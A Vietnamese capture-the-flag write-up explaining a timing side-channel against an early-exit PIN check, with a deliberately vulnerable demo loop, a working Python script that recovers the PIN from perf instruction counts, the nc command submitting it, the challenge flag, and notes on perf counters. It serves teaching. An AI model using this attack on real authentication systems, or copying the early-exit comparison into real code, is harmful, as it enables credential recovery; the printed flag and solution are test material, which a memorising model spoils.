# SideChannel writeup

<img src="./assets/00.png" alt="Problem" width="70%">

---

Đây là chương trình kiểm tra mã PIN, và thông thường dev sẽ mắc một lỗi bảo mật dẫn tới Timing attack, đó là exit sớm ngay khi gặp kí tự không khớp. Ví dụ:

```python
# Demo code có thể bị timing attack
PIN = 12345678
inp = input()

for i in range(8):
    # Kết thúc chương trình sớm ngay khi gặp kí tự khác biệt
    if PIN[i] != inp[i]:
        print("Incorrect password!")
        exit(1)

    # Tiếp tục chạy vòng lặp, nên thời gian chạy sẽ lâu hơn

print("Correct password!")
```

---

Giả sử PIN=12345678, user thử input X=12000000 và Y=13000000, chuỗi X sẽ làm chương trình chạy lâu hơn Y vì khi kiểm tra tới PIN[1], Y[1] != PIN[1] chương trình sẽ thoát luôn, còn X[1] == PIN[1] chương trình sẽ tiếp tục kiểm tra PIN[2] != X[2]

Khai thác như sau

```python
import statistics
import subprocess

ALPHABET = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
PASSWORD = ["0"] * 8

for i in range(8):
    ins = []
    for case in ALPHABET:
        PASSWORD[i] = case
        samp = []
        for _ in range(5):
            p1 = subprocess.Popen(
                ["perf", "stat", "-e", "instructions", "./pin_checker"],
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
            )
            p2 = subprocess.Popen(
                ["grep", "instructions"],
                stdin=p1.stderr,
                stdout=subprocess.PIPE,
                text=True,
            )

            # Let p1 own its pipe end so EOF propagates cleanly to grep
            p1.stderr.close()

            p1.communicate(input=("".join(PASSWORD)).encode())
            output, _ = p2.communicate()
            p1.wait()

            cnt = int(output.split()[0].replace(",", ""))
            samp.append(cnt)
        ins.append(statistics.median(samp))

    med = statistics.median(ins)
    id = 0
    for j in range(len(ins)):
        if abs(ins[j] - med) > abs(ins[id] - med):
            id = j
    PASSWORD[i] = ALPHABET[id]
    print(f"Char {i}:", PASSWORD[i])

print("\nPIN:", "".join(PASSWORD))
```

```text
Char 0: 4
Char 1: 8
Char 2: 3
Char 3: 9
Char 4: 0
Char 5: 5
Char 6: 1
Char 7: 3

PIN: 48390513
```

---

Kết nối tới server để lấy flag

```bash
echo "48390513" | nc chatelaine.cylabacademy.net 47217
```

```text
Verifying that you are a human...
Please enter the master PIN code:
Password correct. Here's your flag:
academy{t1m1ng_4tt4ck_297d9d68}
```

---

Giải thích cấu trúc lệnh và output của perf:

- perf stat: chạy chương trình và đo lường các thông số
- cờ -e: chỉ định các thông số đo lường
- ./pin_checker <<< 88888888: chương trình cần đo lường

- cycles: số nhịp của CPU
- instructions: số lệnh máy CPU thực hiện
- cache-references: số lần CPU tìm kiếm dữ liệu trong bộ nhớ cache
- cache-misses: số lần tìm trong cache không thấy
- L1-dcache-loads: số lần CPU đọc dữ liệu từ L1 Data Cache
- L1-dcache-load-misses: số lần đọc trượt tẩng L1
- LLC-loads: số lần đọc từ Last Level Cache
- LLC-load-misses: số lần đọc trượt -> phải đọc ra tận thanh RAM bên ngoài
- branch-misses: số lần đoán sai hướng rẽ của chương trình để nạp sẵn (if else for while)

- time elapsed: tổng thời gian thực tế từ lúc bấm enter tới khi tiến trình kết thúc
- user: thời gian CPU chạy code của chương trình
- sys: thời gian CPU chạy code hệ điều hành (ghi file, xin RAM, mở mạng,...)

```bash
perf stat -e cycles,instructions,cache-references,cache-misses,L1-dcache-loads,L1-dcache-load-misses,LLC-loads,LLC-load-misses,branch-misses ./pin_checker <<< 88888888
```

```text
Performance counter stats for './pin_checker':

       399,904,628      cycles:u                                                                (85.72%)
       302,865,713      instructions:u                                                          (86.40%)
        30,920,592      cache-references:u                                                      (83.76%)
        27,741,533      cache-misses:u                                                          (87.07%)
       306,486,101      L1-dcache-loads:u                                                       (84.81%)
           153,749      L1-dcache-load-misses:u                                                 (87.90%)
   <not supported>      LLC-loads:u
   <not supported>      LLC-load-misses:u
             5,335      branch-misses:u                                                         (84.35%)

       0.219293283 seconds time elapsed

       0.133376000 seconds user
       0.020208000 seconds sys
```
